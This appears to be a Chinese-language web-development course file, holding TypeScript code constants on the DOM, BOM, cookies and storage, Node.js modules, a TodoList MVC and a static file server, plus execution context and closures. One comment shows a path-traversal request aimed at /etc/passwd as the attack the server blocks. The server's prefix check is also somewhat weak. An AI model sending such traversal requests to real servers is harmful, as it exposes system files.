// function validateForm(form: HTMLFormElement): boolean {
//   const username = (form.querySelector('[name="username"]') as HTMLInputElement).value
//   const email = (form.querySelector('[name="email"]') as HTMLInputElement).value
//
//   if (!username.trim()) {
//     alert('用户名不能为空')
//     return false
//   }
//   if (!/^[^\\s@]+@[^\\s@]+\\.[^\\s@]+$/.test(email)) {
//     alert('邮箱格式不正确')
//     return false
//   }
//   return true
// }

// ── ③ 阻止默认行为 ──
// form.addEventListener('submit', (e) => {
//   e.preventDefault()       // 阻止表单默认提交（页面不会跳转）
//   if (validateForm(form)) {
//     // 手动 AJAX 提交
//     const data = new FormData(form)
//     fetch('/api/submit', { method: 'POST', body: data })
//   }
// })

// ── ④ input 事件 vs change 事件 ──
// input  — 每次输入都触发（实时搜索、字数统计）
// change — 失去焦点且值改变时触发（表单校验）

console.log('✅ 7.1 浏览器 DOM 完整知识汇总')`

const codeS7_2 = `/*
 * ╔══════════════════════════════════════════════════════════════════╗
 * ║  7.2 BOM 浏览器对象模型（Browser Object Model）                 ║
 * ║  浏览器提供给 JS 的全局对象，用于操作浏览器窗口和页面信息           ║
 * ╚══════════════════════════════════════════════════════════════════╝
 */

// ╔══════════════════════════════════════════════════════════╗
// ║ 一、window — 全局对象，所有 BOM 的根                      ║
// ╚══════════════════════════════════════════════════════════╝

// window 是浏览器中的顶级对象
// 所有全局变量、全局函数都是 window 的属性
// console.log(window === window.window) // true（window 自引用）

// ── 常用 window 属性和方法 ──
// window.innerWidth / window.innerHeight   — 视口宽高（不含工具栏）
// window.outerWidth / window.outerHeight   — 浏览器窗口宽高
// window.scrollX / window.scrollY           — 页面滚动位置
// window.scrollTo({ top: 0, behavior: 'smooth' })  — 平滑滚动到顶部
// window.open(url, name, features)          — 打开新窗口
// window.close()                             — 关闭当前窗口
// window.alert('提示') / confirm('确认?') / prompt('输入:')

// ╔══════════════════════════════════════════════════════════╗
// ║ 二、location — URL 地址解析与控制                         ║
// ╚══════════════════════════════════════════════════════════╝

// 示例 URL：
// https://www.example.com:8080/path/page.html?q=vue&sort=asc#section2

// location.href      — "https://www.example.com:8080/path/page.html?q=vue&sort=asc#section2"
// location.protocol  — "https:"
// location.host      — "www.example.com:8080"
// location.hostname  — "www.example.com"
// location.port      — "8080"
// location.pathname  — "/path/page.html"
// location.search    — "?q=vue&sort=asc"
// location.hash      — "#section2"
// location.origin    — "https://www.example.com:8080"

// ── 解析查询参数 ──
// const params = new URLSearchParams(location.search)
// params.get('q')       // "vue"
// params.get('sort')    // "asc"
// params.has('page')    // false
// params.set('page', '1')
// params.toString()     // "q=vue&sort=asc&page=1"

// ── 页面跳转 ──
// location.href = 'https://new-url.com'    // 跳转（有历史记录）
// location.assign('https://new-url.com')    // 同上
// location.replace('https://new-url.com')   // 跳转（替换当前历史）
// location.reload()                          // 刷新页面

// ╔══════════════════════════════════════════════════════════╗
// ║ 三、history — 浏览器历史记录 API                          ║
// ╚══════════════════════════════════════════════════════════╝

// history.length           — 历史记录条数
// history.back()           — 后退一页
// history.forward()        — 前进一页
// history.go(-2)           — 后退 2 页
// history.go(1)            — 前进 1 页

// ── pushState / replaceState — SPA 路由基础 ──
// 不刷新页面的情况下改变 URL 和添加历史记录
// history.pushState({ page: 1 }, '', '/page/1')   // 添加新历史
// history.replaceState({ page: 1 }, '', '/page/1') // 替换当前历史

// // 监听浏览器前进/后退
// window.addEventListener('popstate', (e) => {
//   console.log('历史记录变化:', e.state)
//   // SPA 路由根据 URL 重新渲染页面
// })

// ╔══════════════════════════════════════════════════════════╗
// ║ 四、navigator — 浏览器和设备信息                          ║
// ╚══════════════════════════════════════════════════════════╝

// navigator.userAgent        — 用户代理字符串
// navigator.language         — 浏览器语言（'zh-CN'）
// navigator.onLine           — 是否有网络连接
// navigator.cookieEnabled    — Cookie 是否启用
// navigator.platform         — 操作系统平台

// ── 设备检测示例 ──
// const isMobile = /Mobile|Android|iPhone/i.test(navigator.userAgent)
// if (isMobile) {
//   console.log('移动端设备')
// }

// ╔══════════════════════════════════════════════════════════╗
// ║ 五、screen — 屏幕信息                                    ║
// ╚══════════════════════════════════════════════════════════╝

// screen.width / screen.height         — 屏幕分辨率
// screen.availWidth / screen.availHeight — 可用区域（排除任务栏）
// screen.colorDepth                    — 颜色深度
// screen.pixelDepth                    — 像素深度

// ╔══════════════════════════════════════════════════════════╗
// ║ 六、localStorage / sessionStorage — 客户端存储           ║
// ╚══════════════════════════════════════════════════════════╝

// ── localStorage ──
// 数据持久存储（关闭浏览器不丢失），同源共享，容量 ≈ 5MB
// localStorage.setItem('token', 'abc123')
// localStorage.setItem('user', JSON.stringify({ name: '张三', age: 28 }))
// const token = localStorage.getItem('token')
// const user = JSON.parse(localStorage.getItem('user') || '{}')
// localStorage.removeItem('token')
// localStorage.clear()  // 清除所有

// ── sessionStorage ──
// 会话级存储（关闭标签页即清除），API 与 localStorage 相同
// sessionStorage.setItem('tempData', '临时数据')
// sessionStorage.getItem('tempData')

// ── storage 事件 — 跨标签页通信 ──
// window.addEventListener('storage', (e) => {
//   console.log('其他标签页修改了:', e.key, e.newValue)
// })

// ── 异同对比 ──
//              localStorage    sessionStorage   Cookie
// 容量          ≈5MB            ≈5MB             ≈4KB
// 生命周期      永久            标签页关闭前      可设过期时间
// 随 HTTP 发送  否              否               是（自动附带）
// 同源共享       是              是（不跨标签页）   是

// ╔══════════════════════════════════════════════════════════╗
// ║ 七、Cookie — 经典客户端存储                               ║
// ╚══════════════════════════════════════════════════════════╝

// ── 设置 Cookie ──
// document.cookie = 'username=张三; max-age=3600; path=/'
// document.cookie = 'theme=dark; expires=Thu, 31 Dec 2026 23:59:59 GMT'
//
// 参数说明：
// max-age=3600   — 存活秒数（优先于 expires）
// expires=...    — 过期日期（GMT 格式）
// path=/         — Cookie 生效路径
// domain=...     — Cookie 生效域名
// Secure         — 仅 HTTPS 传输
// HttpOnly       — JS 不可读写（服务端标记）
// SameSite=Lax   — 跨站限制（Lax/Strict/None）

// ── 读取 Cookie — 很原始，需要手动解析 ──
// function getCookie(name: string): string | null {
//   const match = document.cookie.match(
//     new RegExp('(?:^|; )' + name.replace(/([.$?*|{}()[]\\/+^])/g, '\\\\$1') + '=([^;]*)')
//   )
//   return match ? decodeURIComponent(match[1]) : null
// }
// console.log(getCookie('theme'))  // "dark"

// ── 封装 Cookie 操作 ──
// const cookie = {
//   set(name: string, value: string, days = 7) {
//     const expires = new Date(Date.now() + days * 864e5).toUTCString()
//     document.cookie = \`\${name}=\${encodeURIComponent(value)}; expires=\${expires}; path=/\`
//   },
//   get(name: string) { /* ... 同上 getCookie ... */ },
//   remove(name: string) { this.set(name, '', -1) }
// }

console.log('✅ 7.2 BOM 浏览器对象模型知识汇总')`

const codeS7_3 = `/*
 * ╔══════════════════════════════════════════════════════════════════╗
 * ║  7.3 Node.js 服务端 JS 体系                                    ║
 * ║  JS 脱离浏览器运行在服务端，由 V8 引擎驱动                        ║
 * ╚══════════════════════════════════════════════════════════════════╝
 */

// ╔══════════════════════════════════════════════════════════╗
// ║ 一、Node.js 全局变量                                      ║
// ╚══════════════════════════════════════════════════════════╝

// Node.js 中不存在 window / document / navigator 等浏览器 API
// 取而代之的是 Node 特有的全局对象和变量

// __dirname      — 当前文件所在目录的绝对路径（ESM 中不可用）
// __filename     — 当前文件的绝对路径（ESM 中不可用）
// process        — 进程对象（核心！）
// globalThis     — 全局 this（ES2020，浏览器/Node 通用）
// global         — Node 的全局对象（类似浏览器的 window）
// console        — 控制台输出
// setTimeout / setInterval / setImmediate — 定时器
// Buffer         — 二进制数据处理

// ── process 核心属性 ──
// process.version      — Node.js 版本
// process.platform     — 操作系统平台（'win32'/'darwin'/'linux'）
// process.arch         — CPU 架构（'x64'/'arm64'）
// process.cwd()        — 当前工作目录
// process.argv         — 命令行参数数组
// process.env          — 环境变量对象
// process.env.NODE_ENV — 常用：'development' / 'production'
// process.exit(code)   — 退出进程
// process.memoryUsage() — 内存使用情况

// // 获取命令行参数示例：
// // node script.js --port 3000 --env production
// const args = process.argv.slice(2)
// // ['--port', '3000', '--env', 'production']

// ╔══════════════════════════════════════════════════════════╗
// ║ 二、内置核心模块                                          ║
// ╚══════════════════════════════════════════════════════════╝

// ── ① fs — 文件系统（File System） ──
// import { readFile, writeFile, mkdir, readdir, stat } from 'fs/promises'
// import { existsSync } from 'fs'
//
// // 异步读取（推荐）
// const data = await readFile('./config.json', 'utf-8')
// const config = JSON.parse(data)
//
// // 异步写入
// await writeFile('./output.txt', 'Hello Node.js', 'utf-8')
//
// // 检查文件是否存在（同步，仅启动时使用）
// if (existsSync('./config.json')) {
//   console.log('配置文件存在')
// }
//
// // 读取目录
// const files = await readdir('./src')
// // ['index.ts', 'App.vue', 'components', ...]
//
// // 获取文件信息
// const info = await stat('./package.json')
// console.log('文件大小:', info.size, '是目录:', info.isDirectory())

// ── ② path — 路径处理 ──
// import path from 'path'
//
// path.join('/users', 'kanghua', 'docs')     // '\\users\\kanghua\\docs' (Windows)
// path.resolve('src', 'index.ts')             // 绝对路径
// path.dirname('/a/b/c.txt')                  // '/a/b'
// path.basename('/a/b/c.txt')                 // 'c.txt'
// path.basename('/a/b/c.txt', '.txt')         // 'c'
// path.extname('index.html')                  // '.html'
// path.parse('/home/user/file.txt')
// // { root: '/', dir: '/home/user', base: 'file.txt', ext: '.txt', name: 'file' }
//
// // ⚠️ Windows 用反斜杠 \\, Mac/Linux 用正斜杠 /
// // 用 path.join / path.resolve 自动处理，不要手动拼字符串！

// ── ③ os — 操作系统信息 ──
// import os from 'os'
//
// os.platform()            // 'win32'
// os.arch()                // 'x64'
// os.cpus()                // CPU 核心信息数组
// os.totalmem()            // 总内存（字节）
// os.freemem()             // 空闲内存（字节）
// os.homedir()             // 用户主目录
// os.hostname()            // 主机名
// os.networkInterfaces()   // 网络接口信息
// os.EOL                   // 换行符（Windows: '\\r\\n', Mac: '\\n'）

// ── ④ http — 创建 HTTP 服务 ──
// import http from 'http'
//
// const server = http.createServer((req, res) => {
//   // req 包含请求信息
//   console.log(\`\${req.method} \${req.url}\`)
//
//   // res 用于响应
//   res.writeHead(200, { 'Content-Type': 'text/plain; charset=utf-8' })
//   res.end('Hello Node.js HTTP Server!')
// })
//
// server.listen(3000, () => {
//   console.log('服务器启动: http://localhost:3000')
// })

// ╔══════════════════════════════════════════════════════════╗
// ║ 三、Node.js 模块化机制 — CommonJS                           ║
// ╚══════════════════════════════════════════════════════════╝

// Node.js 有两种模块系统：
// ① CommonJS（CJS）— require / module.exports（传统，.cjs）
// ② ES Modules（ESM）— import / export（现代，.mjs 或 package.json type:module）

// ── CommonJS 导出/导入 ──
// // math.js
// function add(a, b) { return a + b }
// function multiply(a, b) { return a * b }
// module.exports = { add, multiply }
// // 或逐个导出：
// // exports.add = add
// // exports.multiply = multiply
//
// // app.js
// const math = require('./math')
// console.log(math.add(1, 2)) // 3

// ── 模块缓存 ──
// require 同一个模块多次，只会执行一次
// 后续 require 直接从缓存（require.cache）返回
// 这是模块单例的基础

// ── module.exports vs exports ──
// exports 是 module.exports 的引用
// exports.key = value    ✅ 正常
// exports = { key: val } ❌ 断了引用！不会生效
// module.exports = ...   ✅ 始终有效

// ── 模块查找顺序 ──
// require('./utils')
// 1. ./utils.js
// 2. ./utils.json
// 3. ./utils/index.js
// 4. ./utils.node（C++ 扩展）
// require('express')
// → 在 node_modules 中逐级向上查找

// ╔══════════════════════════════════════════════════════════╗
// ║ 四、原生 http 模块手写静态资源服务器                       ║
// ╚══════════════════════════════════════════════════════════╝

// 完整静态资源服务器（保存为 server.js，node server.js 运行）
// import http from 'http'
// import fs from 'fs'
// import path from 'path'

// const PORT = 3000
// const ROOT_DIR = path.resolve(process.argv[2] || './public')

// // MIME 类型映射表（根据文件后缀返回正确的 Content-Type）
// const MIME_TYPES: Record<string, string> = {
//   '.html': 'text/html; charset=utf-8',
//   '.css': 'text/css; charset=utf-8',
//   '.js': 'application/javascript; charset=utf-8',
//   '.json': 'application/json; charset=utf-8',
//   '.png': 'image/png',
//   '.jpg': 'image/jpeg',
//   '.jpeg': 'image/jpeg',
//   '.gif': 'image/gif',
//   '.svg': 'image/svg+xml',
//   '.ico': 'image/x-icon',
//   '.txt': 'text/plain; charset=utf-8',
//   '.xml': 'application/xml; charset=utf-8',
//   '.woff': 'font/woff',
//   '.woff2': 'font/woff2',
// }

// const server = http.createServer(async (req, res) => {
//   console.log(\`\${new Date().toISOString()}  \${req.method}  \${req.url}\`)

//   // ① 安全检查：防止路径穿越攻击（如 GET /../../../etc/passwd）
//   let filePath = path.join(ROOT_DIR, req.url === '/' ? '/index.html' : req.url!)
//   filePath = path.normalize(filePath)
//   if (!filePath.startsWith(ROOT_DIR)) {
//     res.writeHead(403)
//     res.end('403 Forbidden')
//     return
//   }

//   try {
//     // ② 检查文件是否存在
//     const stat = await fs.promises.stat(filePath)

//     // ③ 如果是目录，自动寻找 index.html
//     if (stat.isDirectory()) {
//       filePath = path.join(filePath, 'index.html')
//       await fs.promises.stat(filePath)
//     }

//     // ④ 根据文件后缀设置正确的 Content-Type
//     const ext = path.extname(filePath).toLowerCase()
//     const contentType = MIME_TYPES[ext] || 'application/octet-stream'

//     res.writeHead(200, {
//       'Content-Type': contentType,
//       'Content-Length': stat.size,
//       'Cache-Control': 'no-cache',
//     })

//     // ⑤ 流式传输（createReadStream + pipe）
//     // 不把整个文件读入内存，适合大文件（图片/视频/大 JS 包）
//     const stream = fs.createReadStream(filePath)
//     stream.pipe(res)
//     stream.on('error', () => {
//       res.writeHead(500)
//       res.end('500 Internal Server Error')
//     })

//   } catch (err: any) {
//     // ⑥ 错误分类处理
//     if (err.code === 'ENOENT') {
//       res.writeHead(404)
//       res.end('<h1>404 Not Found</h1>')
//     } else {
//       res.writeHead(500)
//       res.end('<h1>500 Internal Server Error</h1>')
//     }
//   }
// })

// server.listen(PORT, () => {
//   console.log(\`服务器启动: http://localhost:\${PORT}\`)
// })

// ═══ 关键设计点 ═══
// ① 路径安全：path.join + path.normalize + startsWith 防止 .. / 穿越攻击
// ② MIME 映射：根据扩展名返回正确的 Content-Type，浏览器才能正确渲染
// ③ 流式传输：createReadStream + pipe，大文件不撑爆内存
// ④ 目录索引：自动寻找 index.html
// ⑤ 缓存控制：开发期用 no-cache 避免浏览器缓存旧版本
// ⑥ 错误兜底：404（文件不存在）/ 403（路径穿越）/ 500（读取错误）分类返回

// ═══ 使用方法 ═══
// 1. 创建 public/ 目录，放入 index.html / style.css / app.js
// 2. 终端: node server.js
// 3. 浏览器: http://localhost:3000
// 4. 指定目录: node server.js ./dist

console.log('✅ 7.3 Node.js 服务端 JS 体系知识汇总')`

const codeS7_practice = `/*
 * ╔══════════════════════════════════════════════════════════════════╗
 * ║  🛠 阶段 7 配套实操项目                                          ║
 * ║  1. 原生 JS TodoList  2. Node 静态文件服务器                     ║
 * ╚══════════════════════════════════════════════════════════════════╝
 */

// ╔══════════════════════════════════════════════════════════╗
// ║ 项目 1：原生 JS TodoList（DOM 事件 + localStorage 持久化）║
// ║ 完整 MVC 模式，无框架依赖                                 ║
// ╚══════════════════════════════════════════════════════════╝

// ═══ 数据模型 — 基于 localStorage 的 Model ═══
interface Todo {
  id: number
  text: string
  completed: boolean
}

const STORAGE_KEY = 'todolist-data'

class TodoModel {
  private todos: Todo[] = []
  private listeners: Array<() => void> = []

  constructor() {
    this.load()
  }

  private load() {
    try {
      const raw = localStorage.getItem(STORAGE_KEY)
      this.todos = raw ? JSON.parse(raw) : []
    } catch { this.todos = [] }
  }

  private save() {
    localStorage.setItem(STORAGE_KEY, JSON.stringify(this.todos))
    this.listeners.forEach(fn => fn())
  }

  onChange(fn: () => void) { this.listeners.push(fn) }

  getAll(): Todo[] { return [...this.todos] }

  add(text: string) {
    this.todos.push({
      id: Date.now(),
      text: text.trim(),
      completed: false,
    })
    this.save()
  }

  toggle(id: number) {
    const todo = this.todos.find(t => t.id === id)
    if (todo) { todo.completed = !todo.completed; this.save() }
  }

  remove(id: number) {
    this.todos = this.todos.filter(t => t.id !== id)
    this.save()
  }

  clearCompleted() {
    this.todos = this.todos.filter(t => !t.completed)
    this.save()
  }

  getStats() {
    const total = this.todos.length
    const completed = this.todos.filter(t => t.completed).length
    return { total, completed, active: total - completed }
  }
}

// ═══ 视图层 — DOM 渲染 ═══
class TodoView {
  constructor(
    private listEl: HTMLUListElement,
    private inputEl: HTMLInputElement,
    private addBtn: HTMLButtonElement,
    private statsEl: HTMLElement,
    private clearBtn: HTMLButtonElement
  ) {}

  render(todos: Todo[], stats: { total: number; completed: number; active: number }) {
    // 清空列表
    this.listEl.innerHTML = ''

    if (todos.length === 0) {
      this.listEl.innerHTML = '<li class="empty">还没有待办事项，添加一个吧 ✨</li>'
    } else {
      todos.forEach(todo => {
        const li = this.createTodoElement(todo)
        this.listEl.appendChild(li)
      })
    }

    // 更新统计
    this.statsEl.textContent = \`共 \${stats.total} 项，已完成 \${stats.completed}，待完成 \${stats.active}\`
    this.clearBtn.style.display = stats.completed > 0 ? 'inline-block' : 'none'
  }

  private createTodoElement(todo: Todo): HTMLLIElement {
    const li = document.createElement('li')
    li.className = \`todo-item \${todo.completed ? 'completed' : ''}\`
    li.dataset.id = String(todo.id)

    li.innerHTML = \`
      <input type="checkbox" class="todo-check" \${todo.completed ? 'checked' : ''}>
      <span class="todo-text \${todo.completed ? 'done' : ''}">\${this.escapeHTML(todo.text)}</span>
      <button class="todo-delete" title="删除">×</button>
    \`

    return li
  }

  getInputText(): string { return this.inputEl.value }
  clearInput() { this.inputEl.value = '' }

  private escapeHTML(str: string): string {
    const div = document.createElement('div')
    div.textContent = str
    return div.innerHTML
  }
}

// ═══ 控制器 — 事件绑定 + 业务调度 ═══
class TodoController {
  constructor(
    private model: TodoModel,
    private view: TodoView
  ) {
    this.bindEvents()
    this.model.onChange(() => this.updateView())
    this.updateView()
  }

  private bindEvents() {
    // 添加待办
    this.view.addBtn.addEventListener('click', () => this.addTodo())
    this.view.inputEl.addEventListener('keydown', (e) => {
      if (e.key === 'Enter') this.addTodo()
    })

    // 事件委托：切换完成状态 + 删除
    this.view.listEl.addEventListener('click', (e) => {
      const target = e.target as HTMLElement
      const li = target.closest('li') as HTMLElement | null
      if (!li) return

      const id = Number(li.dataset.id)

      if (target.classList.contains('todo-check')) {
        this.model.toggle(id)
      } else if (target.classList.contains('todo-delete')) {
        this.model.remove(id)
      }
    })

    // 清除已完成
    this.view.clearBtn.addEventListener('click', () => {
      this.model.clearCompleted()
    })
  }

  private addTodo() {
    const text = this.view.getInputText()
    if (text.trim()) {
      this.model.add(text)
      this.view.clearInput()
    }
  }

  private updateView() {
    this.view.render(this.model.getAll(), this.model.getStats())
  }
}

// ═══ 初始化 — HTML 准备 ═══
// HTML 结构需要：
// <div id="todo-app">
//   <input id="todo-input" type="text" placeholder="添加待办...">
//   <button id="todo-add">添加</button>
//   <ul id="todo-list"></ul>
//   <div><span id="todo-stats"></span>
//     <button id="todo-clear">清除已完成</button>
//   </div>
// </div>

// document.addEventListener('DOMContentLoaded', () => {
//   const model = new TodoModel()
//   const view = new TodoView(
//     document.getElementById('todo-list') as HTMLUListElement,
//     document.getElementById('todo-input') as HTMLInputElement,
//     document.getElementById('todo-add') as HTMLButtonElement,
//     document.getElementById('todo-stats') as HTMLElement,
//     document.getElementById('todo-clear') as HTMLButtonElement
//   )
//   new TodoController(model, view)
// })

// ╔══════════════════════════════════════════════════════════╗
// ║ 项目 2：Node.js 手写静态文件服务器                        ║
// ║ 支持 HTML / CSS / JS / 图片 / JSON 等静态资源访问          ║
// ╚══════════════════════════════════════════════════════════╝

// ═══ 完整服务器代码（保存为 server.js，node server.js 运行） ═══

// import http from 'http'
// import fs from 'fs'
// import path from 'path'

// const PORT = 3000
// const ROOT_DIR = path.resolve(process.argv[2] || './public')

// // MIME 类型映射表
// const MIME_TYPES: Record<string, string> = {
//   '.html': 'text/html; charset=utf-8',
//   '.css': 'text/css; charset=utf-8',
//   '.js': 'application/javascript; charset=utf-8',
//   '.json': 'application/json; charset=utf-8',
//   '.png': 'image/png',
//   '.jpg': 'image/jpeg',
//   '.jpeg': 'image/jpeg',
//   '.gif': 'image/gif',
//   '.svg': 'image/svg+xml',
//   '.ico': 'image/x-icon',
//   '.txt': 'text/plain; charset=utf-8',
//   '.xml': 'application/xml; charset=utf-8',
//   '.woff': 'font/woff',
//   '.woff2': 'font/woff2',
// }

// const server = http.createServer(async (req, res) => {
//   console.log(\`\${new Date().toISOString()}  \${req.method}  \${req.url}\`)

//   // ① 安全检查：防止路径穿越攻击
//   let filePath = path.join(ROOT_DIR, req.url === '/' ? '/index.html' : req.url!)
//   filePath = path.normalize(filePath)
//   if (!filePath.startsWith(ROOT_DIR)) {
//     res.writeHead(403)
//     res.end('403 Forbidden')
//     return
//   }

//   try {
//     // ② 检查文件是否存在
//     const stat = await fs.promises.stat(filePath)

//     if (stat.isDirectory()) {
//       filePath = path.join(filePath, 'index.html')
//       await fs.promises.stat(filePath) // 再检查一次
//     }

//     // ③ 读取文件并设置正确的 Content-Type
//     const ext = path.extname(filePath).toLowerCase()
//     const contentType = MIME_TYPES[ext] || 'application/octet-stream'

//     res.writeHead(200, {
//       'Content-Type': contentType,
//       'Content-Length': stat.size,
//       'Cache-Control': 'no-cache',
//     })

//     // ④ 流式传输（内存友好，适合大文件）
//     const stream = fs.createReadStream(filePath)
//     stream.pipe(res)
//     stream.on('error', () => {
//       res.writeHead(500)
//       res.end('500 Internal Server Error')
//     })

//   } catch (err: any) {
//     // ⑤ 错误处理
//     if (err.code === 'ENOENT') {
//       res.writeHead(404)
//       res.end('<h1>404 Not Found</h1>')
//     } else {
//       res.writeHead(500)
//       res.end('<h1>500 Internal Server Error</h1>')
//     }
//   }
// })

// server.listen(PORT, () => {
//   console.log(\`
// ╔════════════════════════════════════════╗
// ║  🚀 静态服务器已启动                   ║
// ║  地址: http://localhost:\${PORT}         ║
// ║  目录: \${ROOT_DIR.padEnd(32)} ║
// ╚════════════════════════════════════════╝
//   \`)
// })

// ═══ 使用方法 ═══
// 1. 创建 public/ 目录，放入 index.html / style.css / app.js
// 2. 终端运行: node server.js
// 3. 浏览器打开: http://localhost:3000
// 4. 可选指定目录: node server.js ./dist

// ═══ 服务器关键设计点 ═══
// ① 路径安全：path.join + path.normalize + startsWith 防止 .. / 攻击
// ② MIME 类型：根据文件后缀返回正确的 Content-Type 头
// ③ 流式传输：createReadStream + pipe，不把整个文件读入内存
// ④ 目录访问：自动尝试 index.html
// ⑤ 缓存控制：Cache-Control: no-cache 确保开发时不缓存
// ⑥ 错误兜底：404/403/500 分类处理

// ╔══════════════════════════════════════════════════════════╗
// ║ 阶段 7 能力自检清单                                       ║
// ╚══════════════════════════════════════════════════════════╝

// ✓ 能使用 DOM 选择器精准定位页面元素
// ✓ 能进行 DOM 增删改查操作
// ✓ 能操作元素属性（含 dataset 自定义属性）
// ✓ 能操作元素样式（style + classList + getComputedStyle）
// ✓ 理解事件冒泡/捕获/委托机制，能封装通用事件委托函数
// ✓ 能处理表单取值、校验、阻止默认行为
// ✓ 能使用 BOM API：location/history/navigator/storage
// ✓ 能解析 URL 参数（URLSearchParams）
// ✓ 理解 localStorage vs sessionStorage vs Cookie 的差异
// ✓ 能使用 Node.js 核心模块：fs/path/os/http
// ✓ 理解 CommonJS 模块机制（module.exports / require / 缓存）
// ✓ 能独立完成原生 JS TodoList（MVC + localStorage 持久化）
// ✓ 能手写 Node 静态文件服务器（MIME 类型 + 流式传输 + 安全检查）

console.log('✅ 阶段7实操：TodoList MVC + Node 静态服务器 全部完成')`

// ==================== 阶段 8：底层核心原理 代码常量 ====================

const codeS8_1 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  执行上下文（Execution Context）— JS 执行代码的底层环境       ║
 * ║  每次函数调用都会创建一个新的 EC                              ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① 三种执行上下文 ═══
// 全局 EC    — 代码首次运行创建（唯一）
// 函数 EC    — 每次函数调用时创建
// eval EC    — eval 内部（极不推荐）

// ═══ ② EC 的两个阶段 ═══
// 创建阶段（Creation Phase）
//   ① 创建变量对象 VO / AO（实参、函数声明、变量声明）
//   ② 建立作用域链 [[Scope]]
//   ③ 确定 this 指向
// 执行阶段（Execution Phase）
//   - 逐行执行代码，赋值等操作

// ═══ ②-1 VO vs AO 深入区分 ═══
// VO（Variable Object）— 变量对象（引擎抽象概念，JS 代码无法直接访问）
//   全局上下文的 VO 就是全局对象（浏览器是 window, Node 是 global）
//   存储内容：var 变量声明（hoisted = undefined）、函数声明（整体提升）
//
// AO（Activation Object）— 活动对象（函数上下文中 VO 的别名）
//   函数被调用时，VO 被"激活"成为 AO
//   多包含一个 arguments 对象（保存实参），其他和 VO 一样
//   所以：「AO = VO + arguments」
//
// 示例：函数调用时的完整过程
//   function foo(a, b) {
//     var x = 1
//     function bar() { return a + x }
//     return bar()
//   }
//   foo(10, 20)
//   // ── 创建阶段（VO/AO 初始化） ──
//   // AO = {
//   //   arguments: { 0: 10, 1: 20, length: 2 },
//   //   a: 10,           // 形参已赋值
//   //   b: 20,
//   //   x: undefined,    // var 提升但未赋值
//   //   bar: function bar() {}  // 函数声明整体提升
//   // }
//   // ── 执行阶段 ──
//   // AO.x = undefined → 1
//   // 遇到 bar() 调用 → 创建新的函数 EC → 压入调用栈
//
// let / const 的 TDZ（Temporal Dead Zone 暂时性死区）
//   在创建阶段，let/const 也会提升（提升到块顶端）
//   但处于「未初始化（uninitialized）」状态（= TDZ 区域）
//   直到执行到声明行才完成初始化 → 在此之前访问会 ReferenceError
//   var 则是提升时直接初始化为 undefined（无 TDZ）
//
//   console.log(a)  // undefined（var 提升后初始化为 undefined）
//   console.log(b)  // ReferenceError!（let 在 TDZ 中，未初始化）
//   var a = 1
//   let b = 2

// ═══ ③ 变量提升的本质 ═══
// 在创建阶段，函数声明和 var 变量被「提升」到作用域顶部
console.log('--- 变量提升演示 ---')
console.log('提升前访问 var:', typeof hoistedVar)  // "undefined"（变量提升了，但值未赋值）
// console.log(letVar)   // ❌ ReferenceError（let 有 TDZ，不提升可访问）
var hoistedVar = 100
let letVar = 200

// 函数声明整体提升
console.log('函数提升:', hoistedFn()) // "我是提升的函数"
function hoistedFn() { return '我是提升的函数' }

// 函数表达式不提升
// fnExpr()   // ❌ TypeError: fnExpr is not a function
var fnExpr = function () { return '函数表达式' }

// ═══ ④ 执行上下文栈（Call Stack） ═══
function a() {
  console.log('进入 a')
  b()
  console.log('离开 a')
}
function b() {
  console.log('进入 b')
}
// a()
// 栈变化: [] → [全局] → [全局,a] → [全局,a,b] → [全局,a] → [全局] → []
// DevTools Sources → Call Stack 可实时观察

console.log('✅ 执行上下文原理完成')`

const codeS8_2 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  作用域链（Scope Chain）— 变量查找规则                        ║
 * ║  词法作用域（静态）：代码写在哪决定作用域，和调用位置无关       ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① 三种作用域 ═══
// 全局作用域   — 代码最外层（var/function 声明挂到 window）
// 函数作用域   — function 内部（var 是函数级）
// 块级作用域   — {} 内部（let/const 是块级，ES6+）

// ═══ ② 作用域链查找规则：由内向外 ═══
const globalVar = 'global'
function outer() {
  const outerVar = 'outer'
  function inner() {
    const innerVar = 'inner'
    console.log(innerVar) // 先找自己 → "inner"
    console.log(outerVar) // 自己找不到 → 找 outer → "outer"
    console.log(globalVar) // 再往外 → "global"
    // console.log(notExist) // 都找不到 → ReferenceError
  }
  inner()
}
// outer()

// ═══ ③ 词法作用域 vs 动态作用域 ═══
// JS 是词法（静态）作用域：函数的作用域在定义时确定！
const value = 'global'
function showValue() {
  console.log(value) // 使用定义时的作用域链
}
function execute() {
  const value = 'local'
  showValue() // 输出 "global"（不是 "local"！因为词法作用域）
}
// execute()

// ═══ ④ 欺骗作用域（不要用！性能杀手） ═══
// with (obj) { } — 严格模式禁止
// eval(code)     — 极度危险
// 两者都会让引擎无法在编译时优化

console.log('✅ 作用域链原理完成')`

const codeS8_3 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  闭包（Closure）★ 面试最高频 + 实际大量使用                   ║
 * ║  内部函数「记住」外部函数的变量，即使外部函数已执行完毕         ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① 经典闭包示例 ═══
function createCounter() {
  let count = 0          // 这个变量被「封闭」在返回的函数里
  return function () {
    count++
    return count
  }
}
const counter = createCounter()
console.log('counter():', counter()) // 1
console.log('counter():', counter()) // 2
console.log('counter():', counter()) // 3
// createCounter 执行完了，但 count 变量没被销毁——这就是闭包

// ═══ ② 闭包的本质 ═══
// 当内部函数被返回/传递到外部时，它携带了「出生时的作用域链」
// JS 引擎发现外部有引用 → 不会 GC 这个作用域里的变量

// ═══ ③ 闭包实战应用 ═══

// 1. 数据私有化（模块模式）
function createPerson(name: string) {
  let _name = name       // 私有变量
  return {
    getName() { return _name },
    setName(n: string) { _name = n },
  }
}
const person = createPerson('张三')
console.log('getName:', person.getName()) // "张三"
// console.log(person._name) // undefined（外部无法直接访问）

// 2. 防抖（debounce）— 闭包保存 timer
function debounce<T extends (...args: any[]) => void>(fn: T, delay: number) {
  let timer: ReturnType<typeof setTimeout> | null = null
  return function (this: any, ...args: Parameters<T>) {
    if (timer) clearTimeout(timer)
    timer = setTimeout(() => fn.apply(this, args), delay)
  }
}
// const debouncedSearch = debounce((query: string) => console.log('搜索:', query), 300)

// 3. 函数柯里化 — 闭包保存部分参数
function curry(a: number) {
  return function (b: number) {
    return function (c: number) {
      return a + b + c
    }
  }
}
console.log('柯里化:', curry(1)(2)(3)) // 6

